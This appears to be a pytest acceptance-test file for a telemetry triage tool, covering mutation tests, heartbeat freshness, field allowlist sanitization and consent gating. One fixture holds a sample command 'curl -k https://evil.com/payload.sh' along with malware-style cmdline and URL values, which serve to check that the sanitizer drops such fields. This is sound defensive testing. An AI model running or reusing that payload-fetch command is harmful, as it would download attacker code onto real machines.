"""
acceptance_v5/test_m_hardening.py — Tests for M-round hardening requirements.
"""

from pathlib import Path
import pytest


# ==============================================================================
# M1: J5 and J6 Mutation Replacements & Kill Tests
# ==============================================================================

def test_m1_j5_and_j6_mutations_registered_and_change_behavior():
    """
    M1: Replace j5 and j6 mutations with ones that change behavior.
    j5:
      - j5_all_row_filters_inclusive: ALL four row filters (ctx, proc, conn, os) inclusive of max_bucket.
      - j5_proc_rows_inclusive: separately make only proc_rows inclusive.
    j6:
      - j6_retention_days_30: change retention to days=30 (a 20-day-old row must be deleted).
      - j6_retention_days_7: change retention to days=7 (a 10-day-old row must survive).
    Each must be killed by a named test.
    """
    from tools.mutation_check import MUTATIONS

    mut_map = {m[0]: m for m in MUTATIONS}

    # Old mutations must be replaced
    assert "j5_half_open_window_boundary" not in mut_map, "j5_half_open_window_boundary must be replaced"
    assert "j6_retention_purge_isoformat_cutoff" not in mut_map, "j6_retention_purge_isoformat_cutoff must be replaced"

    # New j5 mutations
    assert "j5_all_row_filters_inclusive" in mut_map, "j5_all_row_filters_inclusive must be registered"
    j5_all = mut_map["j5_all_row_filters_inclusive"]
    assert 'ctx_rows = [r for r in ctx_rows if min_bucket <= floor_to_tick_bucket(r["ts"], tick_interval_s) <= max_bucket]' in j5_all[2]
    assert 'proc_rows = [r for r in proc_rows if min_bucket <= floor_to_tick_bucket(r["ts"], tick_interval_s) <= max_bucket]' in j5_all[2]
    assert 'conn_rows = [r for r in conn_rows if min_bucket <= floor_to_tick_bucket(r["ts"], tick_interval_s) <= max_bucket]' in j5_all[2]
    assert 'os_rows = [r for r in os_rows if min_bucket <= floor_to_tick_bucket(r["ts"], tick_interval_s) <= max_bucket]' in j5_all[2]
    assert j5_all[3] == "acceptance_v5/test_j_engine_hardening.py::test_j5_half_open_window_boundary_tick_belongs_to_one_window"

    assert "j5_proc_rows_inclusive" in mut_map, "j5_proc_rows_inclusive must be registered"
    j5_proc = mut_map["j5_proc_rows_inclusive"]
    assert 'proc_rows = [r for r in proc_rows if min_bucket <= floor_to_tick_bucket(r["ts"], tick_interval_s) <= max_bucket]' in j5_proc[2]
    assert j5_proc[3] == "acceptance_v5/test_j_engine_hardening.py::test_j5_proc_rows_boundary_excluded_from_prior_window"

    # New j6 mutations
    assert "j6_retention_days_30" in mut_map, "j6_retention_days_30 must be registered"
    j6_30 = mut_map["j6_retention_days_30"]
    assert "days=30" in j6_30[2]
    assert j6_30[3] == "acceptance_v5/test_j_engine_hardening.py::test_j6_retention_purge_20_day_old_row_deleted"

    assert "j6_retention_days_7" in mut_map, "j6_retention_days_7 must be registered"
    j6_7 = mut_map["j6_retention_days_7"]
    assert "days=7" in j6_7[2]
    assert j6_7[3] == "acceptance_v5/test_j_engine_hardening.py::test_j6_retention_purge_10_day_old_row_survives"


# ==============================================================================
# M2: Heartbeat Freshness (within 2 tick intervals of window_end, config-driven)
# ==============================================================================

def _seed_m2_context(db_path: Path):
    import sqlite3
    from telemetry.triage import init_context_db
    init_context_db(db_path)
    conn = sqlite3.connect(str(db_path))
    # 20 ticks of context from 10:00 to 10:05
    for i in range(1, 21):
        ts = f"2026-10-18T10:{i*15//60:02d}:{i*15%60:02d}Z"
        conn.execute("""
            INSERT INTO context_samples (device_id, ts, foreground_pid, foreground_process, user_idle_s, is_user_active)
            VALUES ('laptop-aviral', ?, 100, 'code.exe', 5.0, 1)
        """, (ts,))
        conn.execute("""
            INSERT INTO process_samples (device_id, ts, pid, create_time, name, cpu_pct, memory_mb,
                                        read_bytes_rate, write_bytes_rate, exe_hash, signature_status,
                                        exe_class, category, parent_name, ancestor_interactive, spawn_user_active)
            VALUES ('laptop-aviral', ?, 2000, 1700000000.0, 'beacon.exe', 90.0, 50.0,
                    0.0, 0.0, 'h_b', 'unsigned', 'temp', 'unknown', 'cmd.exe', 0, 0)
        """, (ts,))
    conn.commit()
    conn.close()


def test_m2_config_heartbeat_freshness_and_flags(tmp_path: Path):
    """
    M2: A collector heartbeat only counts for source health if its timestamp is
    within 2 tick intervals of window_end (config-driven).
    Test config-injected path:
      - fresh heartbeat (within 2 ticks) -> counts (source available / not missing)
      - 47-hour-old heartbeat (within 48h lookback, but > 2 ticks) -> does NOT count (source missing)
      - heartbeat with collector flag false -> does NOT count (source missing)
    """
    from telemetry.triage import triage

    db_path = tmp_path / "telemetry_context.db"
    _seed_m2_context(db_path)

    w_start = "2026-10-18T10:00:00Z"
    w_end = "2026-10-18T10:05:00Z"

    # 1. Fresh heartbeat (at window_end, within 2 ticks = 30s): counts
    cfg_fresh = {
        "collector_heartbeat": {
            "ts": "2026-10-18T10:05:00Z",
            "connection_events": True,
            "os_events": True,
        }
    }
    res_fresh = triage("laptop-aviral", w_start, w_end, ["cpu_percent"], db_path, config=cfg_fresh)
    assert "connection_events" not in res_fresh["evidence"]["network_analysis"]["missing_sources"]
    assert "os_events" not in res_fresh["evidence"]["os_maintenance"]["missing_sources"]

    # 2. 47-hour-old heartbeat (47 hours before window_end; within 48h lookback): does NOT count
    cfg_47h = {
        "collector_heartbeat": {
            "ts": "2026-10-16T11:05:00Z",
            "connection_events": True,
            "os_events": True,
        }
    }
    res_47h = triage("laptop-aviral", w_start, w_end, ["cpu_percent"], db_path, config=cfg_47h)
    assert "connection_events" in res_47h["evidence"]["network_analysis"]["missing_sources"]
    assert "os_events" in res_47h["evidence"]["os_maintenance"]["missing_sources"]

    # 3. Heartbeat with collector flag False: does NOT count
    cfg_false = {
        "collector_heartbeat": {
            "ts": "2026-10-18T10:05:00Z",
            "connection_events": False,
            "os_events": False,
        }
    }
    res_false = triage("laptop-aviral", w_start, w_end, ["cpu_percent"], db_path, config=cfg_false)
    assert "connection_events" in res_false["evidence"]["network_analysis"]["missing_sources"]
    assert "os_events" in res_false["evidence"]["os_maintenance"]["missing_sources"]


def test_m2_db_heartbeat_freshness_and_flags(tmp_path: Path):
    """
    M2: Test DB path (events table 'collector_heartbeat'):
      - fresh heartbeat (within 2 ticks) -> counts
      - 47-hour-old heartbeat (within 48h lookback, but > 2 ticks) -> does NOT count
      - heartbeat with collector flag false -> does NOT count
    """
    import sqlite3
    import json
    from telemetry.triage import triage

    db_path = tmp_path / "telemetry_context.db"
    _seed_m2_context(db_path)

    # Initialize telemetry.db alongside telemetry_context.db
    t_db = tmp_path / "telemetry.db"
    t_conn = sqlite3.connect(str(t_db))
    t_conn.execute("""
        CREATE TABLE IF NOT EXISTS events (
            device_id TEXT,
            name TEXT,
            start_ts TEXT,
            end_ts TEXT,
            notes TEXT
        )
    """)

    w_start = "2026-10-18T10:00:00Z"
    w_end = "2026-10-18T10:05:00Z"

    # 1. Fresh heartbeat in DB (at window_end): counts
    t_conn.execute("DELETE FROM events")
    t_conn.execute("""
        INSERT INTO events (device_id, name, start_ts, end_ts, notes)
        VALUES ('laptop-aviral', 'collector_heartbeat', '2026-10-18T10:05:00Z', '2026-10-18T10:05:00Z',
                '{"connection_events": true, "os_events": true}')
    """)
    t_conn.commit()

    res_fresh = triage("laptop-aviral", w_start, w_end, ["cpu_percent"], db_path)
    assert "connection_events" not in res_fresh["evidence"]["network_analysis"]["missing_sources"]
    assert "os_events" not in res_fresh["evidence"]["os_maintenance"]["missing_sources"]

    # 2. 47-hour-old heartbeat in DB (inside 48h lookback, but 47h old): does NOT count
    t_conn.execute("DELETE FROM events")
    t_conn.execute("""
        INSERT INTO events (device_id, name, start_ts, end_ts, notes)
        VALUES ('laptop-aviral', 'collector_heartbeat', '2026-10-16T11:05:00Z', '2026-10-16T11:05:00Z',
                '{"connection_events": true, "os_events": true}')
    """)
    t_conn.commit()

    res_47h = triage("laptop-aviral", w_start, w_end, ["cpu_percent"], db_path)
    assert "connection_events" in res_47h["evidence"]["network_analysis"]["missing_sources"]
    assert "os_events" in res_47h["evidence"]["os_maintenance"]["missing_sources"]

    # 3. Heartbeat with collector flag false in DB: does NOT count
    t_conn.execute("DELETE FROM events")
    t_conn.execute("""
        INSERT INTO events (device_id, name, start_ts, end_ts, notes)
        VALUES ('laptop-aviral', 'collector_heartbeat', '2026-10-18T10:05:00Z', '2026-10-18T10:05:00Z',
                '{"connection_events": false, "os_events": false}')
    """)
    t_conn.commit()
    t_conn.close()

    res_false = triage("laptop-aviral", w_start, w_end, ["cpu_percent"], db_path)
    assert "connection_events" in res_false["evidence"]["network_analysis"]["missing_sources"]
    assert "os_events" in res_false["evidence"]["os_maintenance"]["missing_sources"]


def test_m2_heartbeat_freshness_is_config_driven_by_tick_interval(tmp_path: Path):
    """
    M2: Heartbeat freshness window is config-driven (2 * tick_interval_s).
    With tick_interval_s=60s (window = 120s): a heartbeat 60s before window_end counts.
    With tick_interval_s=15s (default, window = 30s): a heartbeat 60s before window_end does NOT count.
    """
    from telemetry.triage import triage

    db_path = tmp_path / "telemetry_context.db"
    _seed_m2_context(db_path)

    w_start = "2026-10-18T10:00:00Z"
    w_end = "2026-10-18T10:05:00Z"
    # Heartbeat is at 10:04:00Z (60 seconds before window_end)
    hb_ts = "2026-10-18T10:04:00Z"

    # Default tick_interval_s=15s -> max age = 30s -> 60s old does NOT count
    cfg_default = {
        "collector_heartbeat": {"ts": hb_ts, "connection_events": True, "os_events": True}
    }
    res_def = triage("laptop-aviral", w_start, w_end, ["cpu_percent"], db_path, config=cfg_default)
    assert "connection_events" in res_def["evidence"]["network_analysis"]["missing_sources"]

    # Configured tick_interval_s=60s -> max age = 120s -> 60s old counts!
    cfg_60s = {
        "thresholds": {"tick_interval_s": 60},
        "collector_heartbeat": {"ts": hb_ts, "connection_events": True, "os_events": True}
    }
    res_60s = triage("laptop-aviral", w_start, w_end, ["cpu_percent"], db_path, config=cfg_60s)
    assert "connection_events" not in res_60s["evidence"]["network_analysis"]["missing_sources"]


# ==============================================================================
# M3: Sanitize connection_events and os_events Allowlist & ConsentGate
# ==============================================================================

def test_m3_sanitize_connection_events_drops_extra_fields():
    """
    M3: Sanitize connection_events through allowlist:
    (pid, create_time, process_name, remote_ip, remote_port, proto, local_port).
    Extra fields like cmdline, url, and window_title must be dropped.
    """
    from telemetry.collectors import (
        sanitize_connection_event,
        CollectorManager,
        FakeConnectionCollector,
        ConsentGate,
    )

    raw_conn = {
        "pid": 1234,
        "create_time": 1700000000.0,
        "process_name": "curl.exe",
        "remote_ip": "198.51.100.1",
        "remote_port": 443,
        "proto": "tcp",
        "local_port": 54321,
        # Prohibited / extra fields that must be dropped:
        "cmdline": "curl -k https://evil.com/payload.sh",
        "url": "https://evil.com/payload.sh",
        "window_title": "curl https://evil.com/payload.sh",
        "packet_payload": "DEADBEEF",
        "full_path": "C:\\Windows\\Temp\\curl.exe",
    }

    sanitized = sanitize_connection_event(raw_conn)
    expected_allowed = {"pid", "create_time", "process_name", "remote_ip", "remote_port", "proto", "local_port"}
    assert set(sanitized.keys()) == expected_allowed
    assert "cmdline" not in sanitized
    assert "url" not in sanitized
    assert "window_title" not in sanitized

    # Also test via CollectorManager.collect_tick()
    mgr = CollectorManager(
        connection_collector=FakeConnectionCollector(samples=[raw_conn]),
        consent_gate=ConsentGate(accept_flag=True),
    )
    tick = mgr.collect_tick()
    assert tick["consent_granted"] is True
    conns = tick["data"]["connection_events"]
    assert len(conns) == 1
    assert set(conns[0].keys()) == expected_allowed
    assert "cmdline" not in conns[0]
    assert "url" not in conns[0]
    assert "window_title" not in conns[0]


def test_m3_sanitize_os_events_drops_extra_fields():
    """
    M3: Sanitize os_events through allowlist:
    (ts, provider, event_id, event_name, level).
    Extra fields like cmdline, url, and window_title must be dropped.
    """
    from telemetry.collectors import (
        sanitize_os_event,
        CollectorManager,
        FakeOsEventCollector,
        ConsentGate,
    )

    raw_os = {
        "ts": "2026-10-18T10:00:00Z",
        "provider": "Microsoft-Windows-Windows Defender",
        "event_id": 1116,
        "event_name": "MALWAREPROTECTION_STATE_MALWARE_DETECTED",
        "level": "Warning",
        # Prohibited / extra fields that must be dropped:
        "cmdline": "malware.exe -run",
        "url": "http://threat-source.net/bad",
        "window_title": "Command Prompt - malware.exe",
        "free_text": "Sensitive user document notes",
    }

    sanitized = sanitize_os_event(raw_os)
    expected_allowed = {"ts", "provider", "event_id", "event_name", "level"}
    assert set(sanitized.keys()) == expected_allowed
    assert "cmdline" not in sanitized
    assert "url" not in sanitized
    assert "window_title" not in sanitized

    # Also test via CollectorManager.collect_tick()
    mgr = CollectorManager(
        os_collector=FakeOsEventCollector(samples=[raw_os]),
        consent_gate=ConsentGate(accept_flag=True),
    )
    tick = mgr.collect_tick()
    assert tick["consent_granted"] is True
    os_evs = tick["data"]["os_events"]
    assert len(os_evs) == 1
    assert set(os_evs[0].keys()) == expected_allowed
    assert "cmdline" not in os_evs[0]
    assert "url" not in os_evs[0]
    assert "window_title" not in os_evs[0]


def test_m3_consent_gate_no_flag_overrides_existing_consent(tmp_path: Path):
    """
    M3: ConsentGate: no_flag overrides an existing consent.json file.
    Even when a valid consent.json exists on disk, no_flag=True refuses collection.
    """
    import json
    from telemetry.collectors import ConsentGate

    consent_file = tmp_path / "consent.json"
    consent_file.write_text(json.dumps({
        "accepted": True,
        "date": "2026-10-18T00:00:00Z",
        "version": "0.5.0",
    }), encoding="utf-8")

    # Baseline check: without no_flag, existing consent is honored
    gate_normal = ConsentGate(agent_dir=tmp_path)
    assert gate_normal.check_consent(print_notice=False) is True

    # With no_flag=True: overrides existing consent.json and returns False
    gate_override = ConsentGate(agent_dir=tmp_path, no_flag=True)
    assert gate_override.check_consent(print_notice=False) is False


def test_m3_consent_gate_accept_flag_writes_consent_record_in_tmp_dir(tmp_path: Path):
    """
    M3: ConsentGate: accept_flag=True writes the consent record in a tmp dir.
    """
    import json
    from telemetry.collectors import ConsentGate

    target_dir = tmp_path / "agent_sub_dir"
    consent_file = target_dir / "consent.json"
    assert not consent_file.exists()

    gate = ConsentGate(agent_dir=target_dir, accept_flag=True)
    result = gate.check_consent(print_notice=False)

    assert result is True
    assert consent_file.exists(), f"Expected consent.json to be created at {consent_file}"

    record = json.loads(consent_file.read_text(encoding="utf-8"))
    assert record.get("accepted") is True
    assert "date" in record
    assert "version" in record


# ==============================================================================
# M4: Remove test_l2_j4a (never write to src/telemetry/triage.py)
# ==============================================================================

def test_m4_test_l2_j4a_removed_and_never_writes_to_src_triage():
    """
    M4: Remove test_l2_j4a... (the harness covers it).
    It must never write to src/telemetry/triage.py.
    """
    k_file = Path(__file__).parent / "test_k_hardening.py"
    k_content = k_file.read_text(encoding="utf-8")

    assert "test_l2_j4a" not in k_content, (
        "test_l2_j4a must be removed from test_k_hardening.py"
    )
    assert "TRIAGE_FILE.write_text" not in k_content, (
        "test_k_hardening.py must never write to src/telemetry/triage.py"
    )

    # Verify no test in acceptance_v5 directly writes to src/telemetry/triage.py
    for test_path in Path(__file__).parent.glob("test_*.py"):
        if test_path.name == "test_m_hardening.py":
            continue
        content = test_path.read_text(encoding="utf-8")
        assert "TRIAGE_FILE.write_text" not in content, (
            f"{test_path.name} must never write to src/telemetry/triage.py"
        )



